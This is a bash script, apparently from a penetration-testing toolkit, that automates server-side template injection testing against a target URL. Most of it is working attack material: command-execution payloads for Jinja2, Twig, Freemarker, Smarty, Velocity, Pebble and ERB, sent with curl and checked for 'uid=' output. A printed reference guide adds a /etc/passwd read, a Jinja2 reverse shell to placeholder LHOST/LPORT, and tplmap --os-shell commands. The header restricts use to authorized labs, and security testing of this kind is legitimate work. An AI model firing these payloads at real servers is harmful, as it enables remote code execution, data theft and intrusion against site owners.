#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - SSTI (Server-Side Template Injection) Tester
#
# Usage:
#   ./ssti_tester.sh <URL_WITH_PARAM> [OUTPUT_DIR]
#
# Examples:
#   ./ssti_tester.sh "http://10.10.10.10/greet?name=SSTI"
#   ./ssti_tester.sh "http://10.10.10.10/render" # POST mode
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
OUT="${2:-/tmp/ssti_$(date +%s)}"

if [[ -z "$TARGET_URL" ]]; then
    echo "Usage: $0 'http://TARGET/page?param=SSTI' [OUTPUT_DIR]"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║      SERVER-SIDE TEMPLATE INJECTION TESTER              ║"
echo "║      Jinja2 | Twig | Smarty | Freemarker | Pebble       ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target : $TARGET_URL"
echo "Output : $OUT"
echo

# ─────────────────────────────────────────────
# Detection payloads — each should produce a numeric result
# If you get "49" back → template evaluated math → SSTI confirmed
# ─────────────────────────────────────────────
declare -A DETECT
DETECT["math_basic"]="{{7*7}}"                  # Jinja2, Twig → 49
DETECT["math_twig"]="{{7*'7'}}"                 # Twig → 49, Jinja2 → error, others → 7777777
DETECT["dollar_math"]="\${7*7}"                 # Freemarker, Velocity → 49
DETECT["ruby_erb"]="<%= 7 * 7 %>"              # Ruby ERB → 49
DETECT["smarty"]="${{7*7}}"                     # Smarty → 49
DETECT["mako"]="${{7*7}}"                       # Mako
DETECT["tornado"]="{% raw %}{{7*7}}{% endraw %}"
DETECT["pebble"]="{{ 7 * 7 }}"

declare -A ENGINES
# Jinja2 RCE payloads (Python Flask/Django)
ENGINES["jinja2_rce_id"]="{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}"
ENGINES["jinja2_rce_v2"]="{{ ''.__class__.__mro__[1].__subclasses__()[132].__init__.__globals__['sys'].modules['os'].popen('id').read() }}"
ENGINES["jinja2_rce_v3"]="{{ lipsum.__globals__['os'].popen('id').read() }}"
ENGINES["jinja2_config"]="{{ config }}"
ENGINES["jinja2_config2"]="{{ config.items() }}"
ENGINES["jinja2_settings"]="{{ settings.SECRET_KEY }}"

# Twig RCE (PHP Symfony/Drupal)
ENGINES["twig_rce"]="{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}"
ENGINES["twig_info"]="{{ dump(app) }}"
ENGINES["twig_class"]="{{ _self.getTemplateName() }}"

# Freemarker RCE (Java)
ENGINES["freemarker_rce"]='<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id")}'
ENGINES["freemarker_rce2"]='${\"freemarker.template.utility.Execute\"?new()(\"id\")}'

# Smarty RCE (PHP)
ENGINES["smarty_rce"]='{php}echo `id`;{/php}'
ENGINES["smarty_rce2"]='{system("id")}'
ENGINES["smarty_rce3"]='{"Hello"|system}'

# Velocity RCE (Java)
ENGINES["velocity_rce"]='#set($x="")##$x.class.forName("java.lang.Runtime").getMethod("exec","".class).invoke($x.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")'

# Pebble RCE (Java)
ENGINES["pebble_rce"]='{% set cmd = "id" %}{% set exec = "freemarker.template.utility.Execute"| class %}{{ exec(cmd) }}'

# Ruby ERB RCE
ENGINES["erb_rce"]="<%= `id` %>"

# ─────────────────────────────────────────────
# Test function
# ─────────────────────────────────────────────
HITS=0
TESTED=0

test_payload() {
    local name="$1" payload="$2" expected="${3:-}"

    TESTED=$((TESTED + 1))
    local TEST_URL="${TARGET_URL//SSTI/$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))" 2>/dev/null || echo "$payload")}"

    # (a second curl call here to capture HTTP_CODE was dead code - the
    # value was never read below - and doubled every request, including
    # RCE payloads, for no benefit)
    BODY=$(curl -sk --max-time 8 "$TEST_URL" 2>/dev/null)

    HIT=false

    # Check for RCE evidence (id command output)
    if echo "$BODY" | grep -qiE 'uid=[0-9]+\(|root|www-data'; then
        hit "RCE VIA SSTI: $name"
        echo "$BODY" | grep -iE 'uid=|root|www-data' | head -n 3
        HIT=true
    # Check for math evaluation
    elif [[ -n "$expected" ]] && echo "$BODY" | grep -q "$expected"; then
        hit "SSTI DETECTED: $name (got expected value: $expected)"
        HIT=true
    # Check for template reflection/errors
    elif echo "$BODY" | grep -qiE 'TemplateSyntaxError|jinja|twig|smarty|freemarker|template error|undefined variable'; then
        warn "Template engine exposed (error leak): $name"
        HIT=true
    fi

    if [[ "$HIT" == true ]]; then
        HITS=$((HITS + 1))
        {
            echo "=== HIT: $name ==="
            echo "Payload: $payload"
            echo "URL: $TEST_URL"
            echo "$BODY" | head -n 20
            echo
        } >> "$OUT/ssti_hits.txt"
    fi

    printf "\r[*] %d tested | %d hits | %-40s" "$TESTED" "$HITS" "$name"
}

# ─────────────────────────────────────────────
# Phase 1: Detection
# ─────────────────────────────────────────────
info "Phase 1: Detection payloads (math evaluation)..."
for name in "${!DETECT[@]}"; do
    test_payload "$name" "${DETECT[$name]}" "49"
done
echo

# ─────────────────────────────────────────────
# Phase 2: Engine-Specific RCE
# ─────────────────────────────────────────────
info "Phase 2: Engine-specific RCE payloads..."
for name in "${!ENGINES[@]}"; do
    test_payload "$name" "${ENGINES[$name]}" ""
done
echo
echo

# ─────────────────────────────────────────────
# Reference Guide
# ─────────────────────────────────────────────
echo -e "${CYAN}"
echo "============================================================"
echo "          SSTI EXPLOITATION REFERENCE"
echo "============================================================"
echo -e "${NC}"

echo -e "${GREEN}[JINJA2 — Flask/Python] (Most Common in CTF/Pentest):${NC}"
echo "  # Detection:"
echo "  {{7*7}} → 49"
echo "  {{7*'7'}} → 49 in Twig, 7777777 in Jinja2"
echo
echo "  # File read:"
echo "  {{ ''.__class__.__mro__[1].__subclasses__() }}"
echo "  {{ lipsum.__globals__['os'].popen('cat /etc/passwd').read() }}"
echo
echo "  # Full RCE → reverse shell:"
echo "  {{ lipsum.__globals__['os'].popen('bash -c \"bash -i >& /dev/tcp/LHOST/LPORT 0>&1\"').read() }}"
echo "  {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}"
echo
echo -e "${GREEN}[TWIG — Symfony/PHP]:${NC}"
echo "  {{7*7}} → 49"
echo "  {{7*'7'}} → 49"
echo "  {{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}"
echo
echo -e "${GREEN}[SMARTY — PHP]:${NC}"
echo "  {php}echo shell_exec('id');{/php}"
echo "  {system('id')}"
echo
echo -e "${GREEN}[FREEMARKER — Java]:${NC}"
echo '  <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }'
echo
echo -e "${GREEN}[tplmap — Automated SSTI]:${NC}"
echo "  python3 tplmap.py -u '$TARGET_URL' --os-shell"
echo "  python3 tplmap.py -u '$TARGET_URL' -e Jinja2 --os-cmd 'id'"
echo "  # Install: git clone https://github.com/epinna/tplmap"

echo
ok "SSTI testing complete → $OUT"
[[ -s "$OUT/ssti_hits.txt" ]] && hit "Hits: $OUT/ssti_hits.txt"
